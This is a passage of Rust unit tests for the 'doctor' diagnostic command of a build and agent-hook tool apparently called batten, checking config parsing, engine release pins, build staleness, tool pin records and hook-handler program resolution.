    fn only_the_tools_tables_flat_keys_are_tools() {
        let manifest = "[env]\nX = 1\n\n[tools]\n# note = \"x\"\n\nhk = \"1\"\n\"aqua:cli/cli\" = \"2\"\n\n[tasks.a]\nrun = \"x\"\n";
        assert_eq!(declared_tools(manifest), ["aqua:cli/cli", "hk"]);
    }

    #[test]
    fn a_tree_that_builds_no_mediator_is_not_asked() {
        let cache = crate::run_cache::ParseCache::off();
        let dir = crate::scratch::scratch("doctor-mediator-na");
        assert_eq!(diagnose_mediator(&cache, &dir), Mediator::NotApplicable);
    }

    /// A RELEASE PIN HAS NO BUILD TO COMPARE AGAINST (CLOUD-3120). A tree that
    /// builds the engine but pins a release is served by that released engine
    /// exactly as CI is, so its own unbuilt `target/` is not a mediator fault
    /// and must not ask for the build. A source pin, or none, keeps the
    /// comparison. Fails by: `Unbuilt` over a release-pinned tree with an empty
    /// `target/`, whose repair is a cold release build on every session start.
    #[test]
    fn a_release_pinned_tree_is_not_asked_for_its_build() {
        let cache = crate::run_cache::ParseCache::off();
        let tree = |name: &str, config: Option<&str>| {
            let dir = crate::scratch::scratch(name);
            std::fs::create_dir_all(dir.join("crates/batten")).expect("a crate");
            std::fs::write(dir.join("crates/batten/Cargo.toml"), "# marker\n").expect("a manifest");
            if let Some(config) = config {
                std::fs::write(dir.join(crate::config_model::CONFIG_FILE), config)
                    .expect("a config");
            }
            dir
        };
        let released = tree(
            "doctor-mediator-release-pin",
            Some("version = 1\nengine = { release = \"v0.0.220\" }\n"),
        );
        assert_eq!(
            diagnose_mediator(&cache, &released),
            Mediator::NotApplicable
        );
        let unpinned = tree("doctor-mediator-no-pin", Some("version = 1\n"));
        assert_ne!(
            diagnose_mediator(&cache, &unpinned),
            Mediator::NotApplicable
        );
        let sourced = tree(
            "doctor-mediator-source-pin",
            Some("version = 1\nengine = { source = \"ab\" }\n"),
        );
        assert_ne!(
            diagnose_mediator(&cache, &sourced),
            Mediator::NotApplicable,
            "a source pin's build is the engine"
        );
    }

    /// `path` exists, holding nothing, last modified `seconds` past a fixed base.
    fn stamped(path: &Path, seconds: u64) {
        if let Some(parent) = path.parent() {
            std::fs::create_dir_all(parent).expect("a directory");
        }
        std::fs::File::create(path)
            .expect("a file")
            .set_modified(SystemTime::UNIX_EPOCH + Duration::from_secs(1_000_000 + seconds))
            .expect("the stamp is set");
    }

    #[test]
    fn a_build_is_behind_only_a_strictly_newer_source_or_manifest() {
        let behind = |name: &str, manifest: u64, source: u64| {
            let dir = crate::scratch::scratch(name);
            let built = dir.join("target/release/batten");
            stamped(&built, 100);
            stamped(&dir.join("Cargo.toml"), manifest);
            stamped(&dir.join("crates/batten/src/lib.rs"), source);
            build_is_behind_source(&batten_fsio::disk::Disk, &dir, &built)
        };
        assert!(!behind("doctor-behind-none", 50, 50));
        assert!(behind("doctor-behind-manifest", 200, 50));
        assert!(!behind("doctor-behind-manifest-equal", 100, 50));
        assert!(behind("doctor-behind-source", 50, 200));
        assert!(!behind("doctor-behind-source-equal", 50, 100));
        let unbuilt = crate::scratch::scratch("doctor-behind-unbuilt");
        stamped(&unbuilt.join("Cargo.toml"), 200);
        assert!(!build_is_behind_source(
            &batten_fsio::disk::Disk,
            &unbuilt,
            &unbuilt.join("target/release/batten")
        ));
    }

    #[test]
    fn the_newest_source_is_read_under_src_and_never_under_target() {
        let root = crate::scratch::scratch("doctor-newest-source");
        for (at, seconds) in [
            ("a/src/one.rs", 100),
            ("a/src/two.rs", 100),
            ("a/src/three.rs", 100),
            ("a/src/deep/four.rs", 200),
            ("a/src/five.rs", 100),
            ("a/tests/six.rs", 300),
            ("target/src/seven.rs", 400),
            ("a/build.rs", 500),
        ] {
            stamped(&root.join(at), seconds);
        }
        assert_eq!(
            newest_source_under(&batten_fsio::disk::Disk, &root),
            Some(SystemTime::UNIX_EPOCH + Duration::from_mins(16_670))
        );
    }

    #[test]
    fn a_path_bearing_program_is_checked_where_it_points() {
        let cache = crate::run_cache::ParseCache::off();
        let dir = crate::scratch::scratch("doctor-on-path");
        let program = dir.join("tool");
        std::fs::write(&program, "").expect("a file");
        assert!(on_path(&cache, &program.to_string_lossy()));
        assert!(!on_path(&cache, &dir.join("absent").to_string_lossy()));
        assert!(!on_path(&cache, "batten-no-such-program-anywhere"));
    }

    #[test]
    fn a_config_this_build_resolves_passes_and_a_dropped_row_fails() {
        let clean = repository("doctor-config-clean", Some("version = 1\n"));
        assert_eq!(
            diagnose_config(&crate::run_cache::ParseCache::off(), &clean).line(),
            "config ok"
        );
        let dropped = repository(
            "doctor-config-dropped",
            Some(
                "version = 1\n\n[[hook.handler]]\nid = \"from-a-newer-schema\"\non = \"user-prompt-submit\"\nrun = [\"true\"]\nowner = \"A-1\"\nexpires = \"9999-12-31\"\nthis_key_does_not_exist_in_any_version = true\n",
            ),
        );
        assert_eq!(
            diagnose_config(&crate::run_cache::ParseCache::off(), &dropped).line(),
            "config failed config-rows-dropped"
        );
        let missing = repository("doctor-config-missing", None);
        assert_eq!(
            diagnose_config(&crate::run_cache::ParseCache::off(), &missing).line(),
            "config failed config-missing"
        );
    }

    /// Fails by: the config's presence asked of the disk, so a checkout whose
    /// run holds no config reads `config-invalid` from a file on disk the run
    /// never loaded (AU31).
    #[test]
    fn a_config_absent_from_the_runs_filesystem_is_missing() {
        let dir = repository("doctor-config-files", Some("version = 1\n"));
        let cache = crate::run_cache::ParseCache::off()
            .with_files(std::sync::Arc::new(crate::fsio::memory::Memory::new()));
        assert_eq!(
            diagnose_config(&cache, &dir).line(),
            "config failed config-missing"
        );
    }

    /// Fails by: the toolchain manifest read off the disk, so one only the
    /// run's filesystem holds reads as unreadable (AU31).
    #[test]
    fn the_toolchain_manifest_is_read_through_the_runs_filesystem() {
        use crate::fsio::files::Files as _;
        let files = crate::fsio::memory::Memory::new();
        let manifest = Path::new("/repo/tools.toml");
        assert_eq!(
            diagnose_toolchain(&files, manifest, ""),
            Toolchain::Unreadable
        );
        files.create_dir_all(Path::new("/repo")).unwrap();
        files.replace(manifest, b"[tools]\n").unwrap();
        assert_eq!(
            diagnose_toolchain(&files, manifest, ""),
            Toolchain::Provisioned,
            "a manifest declaring nothing, read from the run's filesystem"
        );
    }

    #[test]
    fn a_declared_transcript_earns_a_check_and_an_undeclared_one_none() {
        let declared = repository(
            "doctor-transcript-declared",
            Some(
                "version = 1\n\n[transcript]\npath = \"session.jsonl\"\nharness = \"claude-code\"\n",
            ),
        );
        assert_eq!(
            transcript_reason(&crate::run_cache::ParseCache::off(), &declared)
                .map(|check| check.line()),
            Some("transcript ok".to_owned())
        );
        let undeclared = repository("doctor-transcript-undeclared", Some("version = 1\n"));
        assert!(transcript_reason(&crate::run_cache::ParseCache::off(), &undeclared).is_none());
    }

    #[test]
    fn the_pin_record_answers_presence_and_the_programs_it_provides() {
        let root = repository("doctor-pin-record", None);
        assert!(record_is_absent(
            &batten_fsio::disk::Disk,
            &batten_ambient::host::HostEnv::default(),
            &root
        ));
        assert!(!provided_by_pin(
            &batten_fsio::disk::Disk,
            &batten_ambient::host::HostEnv::default(),
            &root,
            "tool"
        ));
        assert_eq!(
            minted(
                &batten_fsio::disk::Disk,
                &batten_ambient::host::HostEnv::default(),
                crate::facts::Fact::Pinned,
                &root
            ),
            Some(false)
        );
        let manifest = root.join("tools.toml");
        std::fs::write(&manifest, "[tools]\n").expect("the manifest");
        let programs = std::collections::BTreeSet::from(["tool".to_owned()]);
        assert!(crate::pinned::record(
            &batten_fsio::disk::Disk,
            &batten_ambient::host::HostEnv::default(),
            &root,
            &[manifest],
            &programs
        ));
        assert!(!record_is_absent(
            &batten_fsio::disk::Disk,
            &batten_ambient::host::HostEnv::default(),
            &root
        ));
        assert!(provided_by_pin(
            &batten_fsio::disk::Disk,
            &batten_ambient::host::HostEnv::default(),
            &root,
            "tool"
        ));
        assert!(!provided_by_pin(
            &batten_fsio::disk::Disk,
            &batten_ambient::host::HostEnv::default(),
            &root,
            "other"
        ));
        assert_eq!(
            minted(
                &batten_fsio::disk::Disk,
                &batten_ambient::host::HostEnv::default(),
                crate::facts::Fact::Pinned,
                &root
            ),
            Some(true)
        );
    }

    #[test]
    fn the_task_record_is_minted_once_written() {
        let root = repository("doctor-task-record", None);
        assert_eq!(
            minted(
                &batten_fsio::disk::Disk,
                &batten_ambient::host::HostEnv::default(),
                crate::facts::Fact::Tasks,
                &root
            ),
            Some(false)
        );
        let manifest = root.join("tasks.toml");
        std::fs::write(&manifest, "[tasks.a]\nrun = \"x\"\n").expect("the manifest");
        let tasks = std::collections::BTreeMap::from([("a".to_owned(), None)]);
        assert!(crate::taskset::record(
            &batten_fsio::disk::Disk,
            &batten_ambient::host::HostEnv::default(),
            &root,
            &[manifest],
            &tasks
        ));
        assert_eq!(
            minted(
                &batten_fsio::disk::Disk,
                &batten_ambient::host::HostEnv::default(),
                crate::facts::Fact::Tasks,
                &root
            ),
            Some(true)
        );
        assert!(has_session_start_reader(
            &batten_fsio::disk::Disk,
            crate::facts::Fact::Pinned
        ));
        assert!(has_session_start_reader(
            &batten_fsio::disk::Disk,
            crate::facts::Fact::Tasks
        ));
        assert!(!has_session_start_reader(
            &batten_fsio::disk::Disk,
            crate::facts::Fact::Keys
        ));
    }

    #[test]
    fn an_unreachable_program_fails_its_check_and_names_the_absent_record() {
        let missing = diagnose(
            &crate::run_cache::ParseCache::off(),
            &repository(
                "doctor-diagnose-missing",
                Some(&command_rule("definitely-not-a-real-program-xyz")),
            ),
        );
        assert_eq!(
            check(&missing, COMMAND_PROGRAMS).line(),
            "command-programs failed program-not-on-path definitely-not-a-real-program-xyz"
        );
        assert_eq!(
            check(&missing, PIN_RECORD).line(),
            "pin-record failed pin-record-absent definitely-not-a-real-program-xyz"
        );
        let present = diagnose(
            &crate::run_cache::ParseCache::off(),
            &repository("doctor-diagnose-present", Some(&command_rule("sh -c true"))),
        );
        assert_eq!(
            check(&present, COMMAND_PROGRAMS).line(),
            "command-programs ok"
        );
        assert_eq!(check(&present, PIN_RECORD).line(), "pin-record ok");
    }

    #[test]
    fn a_handler_whose_program_resolves_passes_and_one_that_does_not_fails() {
        let handler = |program: &str| {
            format!(
                "version = 1\n\n[[hook.handler]]\nid = \"h\"\non = \"user-prompt-submit\"\nrun = [\"{program}\"]\nowner = \"A-1\"\n"
            )
        };
        let resolves = diagnose(
            &crate::run_cache::ParseCache::off(),
            &repository("doctor-handler-resolves", Some(&handler("sh"))),
        );
        assert_eq!(check(&resolves, HOOK_HANDLERS).line(), "hook-handlers ok");
        let unresolved = diagnose(
            &crate::run_cache::ParseCache::off(),
            &repository(
                "doctor-handler-unresolved",
                Some(&handler("definitely-not-a-real-program-xyz")),
            ),
        );
        assert_eq!(
            check(&unresolved, HOOK_HANDLERS).line(),
            "hook-handlers failed handler-program-unresolvable"
        );
    }
}

// The compiled-binary suite over `doctor`: the mediator comparison reads the
// `PATH` a subprocess is handed, and the merged-surface count the home it is.
// The session-start chain over the binary: which facts a registered rule reads
// and whether this session minted them.
